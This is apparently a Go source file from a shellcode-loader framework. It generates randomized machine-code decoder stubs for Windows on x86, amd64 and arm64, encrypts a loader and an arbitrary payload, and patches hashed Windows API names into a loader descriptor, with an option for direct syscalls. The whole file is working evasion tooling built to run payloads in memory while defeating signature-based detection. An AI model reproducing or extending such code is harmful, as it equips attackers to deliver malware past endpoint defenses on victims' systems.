package stage0

import (
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"io"
)

const DecoderSize = 4096

const (
	randomizedDescriptorSize = 480
	descriptorFlagsOffset    = 12
	directSyscallsFlag       = 0x200
	descriptorHashIVOffset   = 32
	descriptorKeyOffset      = 40
	descriptorCounterOffset  = 56
	descriptorReservedOffset = 72
	descriptorHashesOffset   = 80
	decoderKeyOffset         = 224
	decoderKeyLengthOffset   = 240
)

var descriptorAPINames = [...]string{
	"ntdll.dll",
	"kernel32.dll",
	"LdrLoadDll",
	"LdrGetProcedureAddress",
	"LdrUnloadDll",
	"VirtualAlloc",
	"VirtualFree",
	"VirtualProtect",
	"FlushInstructionCache",
	"RtlAddFunctionTable",
	"RtlDeleteFunctionTable",
	"NtCreateSection",
	"NtMapViewOfSection",
	"NtUnmapViewOfSection",
	"CreateFileW",
	"CloseHandle",
	"NtProtectVirtualMemory",
}

var directDescriptorAPINames = [...]string{
	"ntdll.dll",
	"RtlDosPathNameToNtPathName_U",
	"LdrLoadDll",
	"LdrGetProcedureAddress",
	"LdrUnloadDll",
	"NtAllocateVirtualMemory",
	"NtFreeVirtualMemory",
	"RtlFreeHeap",
	"NtFlushInstructionCache",
	"RtlAddFunctionTable",
	"RtlDeleteFunctionTable",
	"NtCreateSection",
	"NtMapViewOfSection",
	"NtUnmapViewOfSection",
	"NtOpenFile",
	"NtClose",
	"NtProtectVirtualMemory",
}

// PatchHashes writes the hash IV and all seventeen ordered name hashes into config.
// config must begin at the trailing 480-byte descriptor; all other fields are
// left unchanged. An IV of zero is useful for non-randomized loader images.
// Descriptor flag 0x200 selects the direct-syscall hash profile.
func PatchHashes(config []byte, iv uint64) error {
	if len(config) < randomizedDescriptorSize {
		return fmt.Errorf("stage0: config is %d bytes, need at least %d", len(config), randomizedDescriptorSize)
	}
	binary.LittleEndian.PutUint64(config[descriptorHashIVOffset:], iv)
	names := descriptorAPINames
	if binary.LittleEndian.Uint32(config[descriptorFlagsOffset:])&directSyscallsFlag != 0 {
		names = directDescriptorAPINames
	}
	for i, name := range names {
		binary.LittleEndian.PutUint64(config[descriptorHashesOffset+i*8:], maruHash(name, iv))
	}
	return nil
}

// Randomize prepends a native loader decoder and encrypts private copies of loader and payload.
func Randomize(arch string, loader, payload []byte, entropy io.Reader) ([]byte, error) {
	switch arch {
	case "386", "amd64", "arm64":
	default:
		return nil, fmt.Errorf("stage0: unsupported Windows architecture %q", arch)
	}
	if len(loader) < randomizedDescriptorSize {
		return nil, fmt.Errorf("stage0: loader is %d bytes, need at least %d", len(loader), randomizedDescriptorSize)
	}
	if uint64(len(loader)) > uint64(^uint32(0)) {
		return nil, fmt.Errorf("stage0: loader is too large: %d bytes", len(loader))
	}
	maxInt := int(^uint(0) >> 1)
	if len(loader) > maxInt-DecoderSize || len(payload) > maxInt-DecoderSize-len(loader) {
		return nil, fmt.Errorf("stage0: randomized image is too large")
	}
	if entropy == nil {
		entropy = rand.Reader
	}

	var randomFields [40]byte
	if _, err := io.ReadFull(entropy, randomFields[:]); err != nil {
		return nil, fmt.Errorf("stage0: read payload randomness: %w", err)
	}
	var keySelector [1]byte
	if _, err := io.ReadFull(entropy, keySelector[:]); err != nil {
		return nil, fmt.Errorf("stage0: read loader key length: %w", err)
	}
	loaderKeyLengths := [...]int{4, 8, 16}
	loaderKeyLength := loaderKeyLengths[int(keySelector[0])%len(loaderKeyLengths)]
	var randomLoaderKey [16]byte
	if _, err := io.ReadFull(entropy, randomLoaderKey[:]); err != nil {
		return nil, fmt.Errorf("stage0: read loader key: %w", err)
	}
	loaderKey := randomLoaderKey[:loaderKeyLength]

	out := make([]byte, DecoderSize+len(loader)+len(payload))
	if _, err := io.ReadFull(entropy, out[:DecoderSize]); err != nil {
		return nil, fmt.Errorf("stage0: read decoder randomness: %w", err)
	}
	if err := buildDecoder(arch, out[:DecoderSize], len(loader), loaderKey); err != nil {
		return nil, err
	}
	binary.LittleEndian.PutUint32(out[244:], uint32(DecoderSize+len(loader)))
	copy(out[252:256], []byte{'C', 'R', '0', '2'})

	loaderOut := out[DecoderSize : DecoderSize+len(loader)]
	payloadOut := out[DecoderSize+len(loader):]
	copy(loaderOut, loader)
	copy(payloadOut, payload)
	descriptor := loaderOut[len(loaderOut)-randomizedDescriptorSize:]
	iv := binary.LittleEndian.Uint64(randomFields[0:8])
	copy(descriptor[descriptorKeyOffset:], randomFields[8:24])
	copy(descriptor[descriptorCounterOffset:], randomFields[24:40])
	binary.LittleEndian.PutUint64(descriptor[descriptorReservedOffset:], uint64(len(loader)))
	if err := PatchHashes(descriptor, iv); err != nil {
		return nil, err
	}

	var key, counter [16]byte
	copy(key[:], randomFields[8:24])
	copy(counter[:], randomFields[24:40])
	arxCTR(payloadOut, &key, &counter)
	for i := range loaderOut {
		loaderOut[i] ^= loaderKey[i%len(loaderKey)]
	}
	return out, nil
}

type decoderChoices struct {
	nop            bool
	swapRegisters  bool
	decrementFirst bool
	directBranch   bool
}

func choicesFromPrefix(prefix []byte) decoderChoices {
	return decoderChoices{
		nop:            prefix[248]&1 != 0,
		swapRegisters:  prefix[249]&1 != 0,
		decrementFirst: prefix[250]&1 != 0,
		directBranch:   prefix[251]&1 != 0,
	}
}

func buildDecoder(arch string, prefix []byte, loaderSize int, key []byte) error {
	choices := choicesFromPrefix(prefix)
	var code []byte
	var err error
	switch arch {
	case "386":
		code, err = decoder386(loaderSize, len(key), choices)
	case "amd64":
		code, err = decoderAMD64(loaderSize, len(key), choices)
	case "arm64":
		code, err = decoderARM64(loaderSize, len(key), choices)
	}
	if err != nil {
		return err
	}
	if len(code) > decoderKeyOffset {
		return fmt.Errorf("stage0: %s decoder is too large: %d bytes", arch, len(code))
	}
	copy(prefix, code)
	copy(prefix[decoderKeyOffset:], key)
	prefix[decoderKeyLengthOffset] = byte(len(key))
	return nil
}

type decoderBranch struct {
	offset int
	label  string
	near   bool
}

type decoderAssembler struct {
	code     []byte
	labels   map[string]int
	branches []decoderBranch
}

func newDecoderAssembler() *decoderAssembler {
	return &decoderAssembler{labels: make(map[string]int)}
}

func (a *decoderAssembler) emit(b ...byte) {
	a.code = append(a.code, b...)
}

func (a *decoderAssembler) emit32(v uint32) {
	var b [4]byte
	binary.LittleEndian.PutUint32(b[:], v)
	a.emit(b[:]...)
}

func (a *decoderAssembler) mark(label string) {
	a.labels[label] = len(a.code)
}

func (a *decoderAssembler) branch8(opcode byte, label string) {
	a.emit(opcode, 0)
	a.branches = append(a.branches, decoderBranch{offset: len(a.code) - 1, label: label})
}

func (a *decoderAssembler) resolveX86() ([]byte, error) {
	for _, branch := range a.branches {
		target, ok := a.labels[branch.label]
		if !ok {
			return nil, fmt.Errorf("stage0: unknown decoder label %q", branch.label)
		}
		if branch.near {
			displacement := target - (branch.offset + 4)
			binary.LittleEndian.PutUint32(a.code[branch.offset:], uint32(int32(displacement)))
			continue
		}
		displacement := target - (branch.offset + 1)
		if displacement < -128 || displacement > 127 {
			return nil, fmt.Errorf("stage0: decoder branch is out of range")
		}
		a.code[branch.offset] = byte(int8(displacement))
	}
	return a.code, nil
}

func emitLEA386(a *decoderAssembler, register byte, anchor int, target int) {
	a.emit(0x8d, 0x85|register<<3)
	a.emit32(uint32(int32(target - anchor)))
}

func decoder386(loaderSize, keySize int, choices decoderChoices) ([]byte, error) {
	a := newDecoderAssembler()
	if choices.nop {
		a.emit(0x90)
	}
	a.emit(0x55, 0x53, 0x56, 0xe8)
	a.emit32(0)
	anchor := len(a.code)
	a.emit(0x5d)
	dataRegister, keyRegister := byte(0), byte(2)
	if choices.swapRegisters {
		dataRegister, keyRegister = keyRegister, dataRegister
	}
	emitLEA386(a, dataRegister, anchor, DecoderSize)
	emitLEA386(a, keyRegister, anchor, decoderKeyOffset)
	a.emit(0xb9)
	a.emit32(uint32(loaderSize))
	a.emit(0x31, 0xf6)
	a.mark("loop")
	a.emit(0x85, 0xc9)
	if choices.nop {
		a.emit(0x90)
	}
	a.branch8(0x74, "done")
	a.emit(0x8a, 0x1c, 0x30|keyRegister)
	a.emit(0x30, 0x18|dataRegister)
	if choices.decrementFirst {
		a.emit(0x49)
	}
	a.emit(0x40|dataRegister, 0x46, 0x83, 0xfe, byte(keySize))
	a.branch8(0x75, "index_ready")
	a.emit(0x31, 0xf6)
	a.mark("index_ready")
	if !choices.decrementFirst {
		a.emit(0x49)
	}
	a.branch8(0xeb, "loop")
	a.mark("done")
	if !choices.directBranch {
		// EBP still holds our anchor here; the pops restore the caller's EBP.
		emitLEA386(a, dataRegister, anchor, DecoderSize)
	}
	a.emit(0x5e, 0x5b, 0x5d)
	if choices.directBranch {
		a.emit(0xe9)
		a.emit32(uint32(int32(DecoderSize - (len(a.code) + 4))))
	} else {
		a.emit(0xff, 0xe0|dataRegister)
	}
	return a.resolveX86()
}

func decoderAMD64(loaderSize, keySize int, choices decoderChoices) ([]byte, error) {
	a := newDecoderAssembler()
	if choices.nop {
		a.emit(0x90)
	}
	a.emit(0x48, 0x8d, 0x05)
	a.emit32(uint32(int32(DecoderSize - (len(a.code) + 4))))
	a.emit(0x48, 0x8d, 0x15)
	a.emit32(uint32(int32(decoderKeyOffset - (len(a.code) + 4))))
	a.emit(0xb9)
	a.emit32(uint32(loaderSize))
	a.emit(0x45, 0x31, 0xc0)
	a.mark("loop")
	a.emit(0x48, 0x85, 0xc9)
	if choices.nop {
		a.emit(0x90)
	}
	a.branch8(0x74, "done")
	a.emit(0x46, 0x8a, 0x0c, 0x02, 0x44, 0x30, 0x08)
	if choices.decrementFirst {
		a.emit(0x48, 0xff, 0xc9)
	}
	a.emit(0x48, 0xff, 0xc0, 0x49, 0xff, 0xc0, 0x49, 0x83, 0xf8, byte(keySize))
	a.branch8(0x75, "index_ready")
	a.emit(0x45, 0x31, 0xc0)
	a.mark("index_ready")
	if !choices.decrementFirst {
		a.emit(0x48, 0xff, 0xc9)
	}
	a.branch8(0xeb, "loop")
	a.mark("done")
	if choices.directBranch {
		a.emit(0xe9)
		a.emit32(uint32(int32(DecoderSize - (len(a.code) + 4))))
	} else {
		a.emit(0x48, 0x8d, 0x05)
		a.emit32(uint32(int32(DecoderSize - (len(a.code) + 4))))
		a.emit(0xff, 0xe0)
	}
	return a.resolveX86()
}

func arm64ADR(rd uint32, at, target int) uint32 {
	displacement := target - at
	imm := uint32(displacement) & 0x1fffff
	return 0x10000000 | (imm&3)<<29 | (imm>>2)<<5 | rd
}

func arm64MOVZ(rd uint32, value uint16, shift uint32) uint32 {
	return 0xd2800000 | (shift/16)<<21 | uint32(value)<<5 | rd
}

func arm64MOVK(rd uint32, value uint16, shift uint32) uint32 {
	return 0xf2800000 | (shift/16)<<21 | uint32(value)<<5 | rd
}

func arm64AddImmediate(rd, rn, value uint32) uint32 {
	return 0x91000000 | value<<10 | rn<<5 | rd
}

func arm64SubsImmediate(rd, rn, value uint32) uint32 {
	return 0xf1000000 | value<<10 | rn<<5 | rd
}

func arm64CBZ(rt uint32, at, target int) uint32 {
	return 0xb4000000 | uint32((target-at)/4)&0x7ffff<<5 | rt
}

func arm64B(at, target int) uint32 {
	return 0x14000000 | uint32((target-at)/4)&0x3ffffff
}

func arm64BCond(condition uint32, at, target int) uint32 {
	return 0x54000000 | uint32((target-at)/4)&0x7ffff<<5 | condition
}

func decoderARM64(loaderSize, keySize int, choices decoderChoices) ([]byte, error) {
	instructions := make([]uint32, 0, 48)
	labels := make(map[string]int)
	type fixup struct {
		index    int
		label    string
		kind     string
		argument uint32
	}
	var fixups []fixup
	emit := func(instruction uint32) {
		instructions = append(instructions, instruction)
	}
	mark := func(label string) {
		labels[label] = len(instructions) * 4
	}
	branch := func(kind, label string, argument uint32) {
		fixups = append(fixups, fixup{index: len(instructions), label: label, kind: kind, argument: argument})
		emit(0)
	}
	if choices.nop {
		emit(0xd503201f)
	}
	emit(arm64ADR(7, len(instructions)*4, DecoderSize))
	emit(arm64ADR(0, len(instructions)*4, DecoderSize))
	emit(arm64ADR(2, len(instructions)*4, decoderKeyOffset))
	emit(arm64MOVZ(1, uint16(loaderSize), 0))
	if uint32(loaderSize)>>16 != 0 {
		emit(arm64MOVK(1, uint16(uint32(loaderSize)>>16), 16))
	}
	emit(arm64MOVZ(3, 0, 0))
	mark("loop")
	branch("cbz", "done", 1)
	if choices.nop {
		emit(0xd503201f)
	}
	emit(0x38636844)
	emit(0x39400005)
	emit(0x4a0400a5)
	emit(0x39000005)
	if choices.decrementFirst {
		emit(arm64SubsImmediate(1, 1, 1))
	}
	emit(arm64AddImmediate(0, 0, 1))
	emit(arm64AddImmediate(3, 3, 1))
	emit(arm64SubsImmediate(31, 3, uint32(keySize)))
	branch("bcond", "index_ready", 1)
	emit(arm64MOVZ(3, 0, 0))
	mark("index_ready")
	if !choices.decrementFirst {
		emit(arm64SubsImmediate(1, 1, 1))
	}
	branch("b", "loop", 0)
	mark("done")
	emit(0xd5033b9f)
	emit(0xd5033fdf)
	if choices.directBranch {
		branch("b", "loader", 0)
	} else {
		emit(0xd61f00e0)
	}
	labels["loader"] = DecoderSize
	for _, fixup := range fixups {
		at := fixup.index * 4
		target := labels[fixup.label]
		switch fixup.kind {
		case "cbz":
			instructions[fixup.index] = arm64CBZ(fixup.argument, at, target)
		case "b":
			instructions[fixup.index] = arm64B(at, target)
		case "bcond":
			instructions[fixup.index] = arm64BCond(fixup.argument, at, target)
		}
	}
	code := make([]byte, len(instructions)*4)
	for i, instruction := range instructions {
		binary.LittleEndian.PutUint32(code[i*4:], instruction)
	}
	return code, nil
}
